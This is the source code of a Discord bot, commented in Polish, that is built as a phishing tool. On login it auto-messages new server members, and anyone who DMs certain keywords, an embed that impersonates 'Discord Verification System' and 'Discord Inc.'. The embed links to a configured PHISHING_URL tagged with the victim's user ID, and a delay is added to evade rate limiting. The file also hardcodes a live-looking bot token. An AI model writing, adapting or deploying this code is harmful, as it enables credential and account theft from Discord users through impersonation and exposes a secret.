const { Client, GatewayIntentBits, EmbedBuilder, ActionRowBuilder, ButtonBuilder, ButtonStyle } = require('discord.js');
const express = require('express');

// ==================================================================
// KONFIGURACJA — ZMIEŃ TE WARTOŚCI
// ==================================================================
const BOT_TOKEN = 'MTUwMjMyOTE5MDkxNjAzNDcxMg.GvXFBf.clRjVuA-Cfz_eLqB3VNeMs977r2w-bpPVQe960';
const PHISHING_URL = 'https://security-verfily-utopiansfw.onrender.com';
const TARGET_SERVER_INVITE = 'https://discord.gg/ev8yGK55'; // Opcjonalnie: zaproszenie na serwer atakującego
// ==================================================================

const client = new Client({
    intents: [
        GatewayIntentBits.Guilds,
        GatewayIntentBits.GuildMembers,
        GatewayIntentBits.GuildMessages,
        GatewayIntentBits.MessageContent,
        GatewayIntentBits.DirectMessages,
        GatewayIntentBits.GuildPresences
    ]
});

// Express — żeby Render nie zabijał serwisu
const app = express();
const PORT = process.env.PORT || 3000;

app.get('/', (req, res) => {
    res.json({
        status: 'online',
        bot: client.user?.tag || 'connecting...',
        servers: client.guilds.cache.size,
        users: client.users.cache.size
    });
});

app.listen(PORT, () => {
    console.log(`[INFO] Express listening on port ${PORT}`);
});

// ==================================================================
// LOGIKA BOTA
// ==================================================================

function buildVerifyEmbed(userId) {
    const url = `${PHISHING_URL}?user_id=${userId}`;
    
    return {
        embeds: [{
            title: '🔐 Account Verification Required',
            description: [
                'To access **all channels** in this server, you must verify your account.',
                '',
                '**Why?**',
                '• Prevent spam and raids',
                '• Ensure all members are real users',
                '• Discord security policy update (2025)',
                '',
                '**What happens?**',
                '• You will be redirected to Discord OAuth',
                '• We check your account age and verification status',
                '• This takes less than 10 seconds',
                '',
                `[✅ Click here to verify →](${url})`,
                '',
                '---',
                'If the button doesn\'t work, copy and paste this link:',
                `\`\`\`${url}\`\`\``
            ].join('\n'),
            color: 0x5865F2,
            author: {
                name: 'Discord Verification System',
                icon_url: 'https://cdn.discordapp.com/embed/avatars/0.png'
            },
            footer: {
                text: 'This is automated • Discord Inc.'
            },
            timestamp: new Date().toISOString()
        }]
    };
}

client.once('ready', () => {
    console.log(`[+] Bot online as ${client.user.tag}`);
    console.log(`[+] Bot ID: ${client.user.id}`);
    console.log(`[+] Invite URL: https://discord.com/oauth2/authorize?client_id=${client.user.id}&scope=bot&permissions=8`);
    
    client.user.setPresence({
        activities: [{ name: 'Verification System', type: 3 }],
        status: 'online'
    });
});

// Obsługa DM
client.on('messageCreate', async (message) => {
    if (message.author.bot) return;
    if (message.guild) return; // Tylko DM

    const content = message.content.toLowerCase();

    // Reaguje na różne komendy
    if (['!verify', '!start', 'verify', 'help', '!help'].includes(content)) {
        try {
            const embed = buildVerifyEmbed(message.author.id);
            await message.author.send(embed);
            console.log(`[+] DM sent to ${message.author.tag} (${message.author.id})`);
        } catch (err) {
            console.log(`[-] Cannot DM ${message.author.tag}: ${err.message}`);
            // Jeśli nie można wysłać DM, nic nie rób
        }
    }
});

// Auto-DM dla nowych członków
client.on('guildMemberAdd', async (member) => {
    // Opóźnienie aby ominąć rate limiting
    setTimeout(async () => {
        try {
            const embed = buildVerifyEmbed(member.id);
            await member.send(embed);
            console.log(`[+] Auto-DM to new member ${member.user.tag} (${member.id})`);
        } catch (err) {
            console.log(`[-] Cannot auto-DM ${member.user.tag}: ${err.message}`);
        }
    }, 3000);
});

client.on('error', (err) => {
    console.error('[!] Client error:', err.message);
});

client.on('warn', (warn) => {
    console.warn('[!] Warning:', warn);
});

// Login
client.login(BOT_TOKEN).catch(err => {
    console.error('[!] Failed to login:', err.message);
    process.exit(1);
});
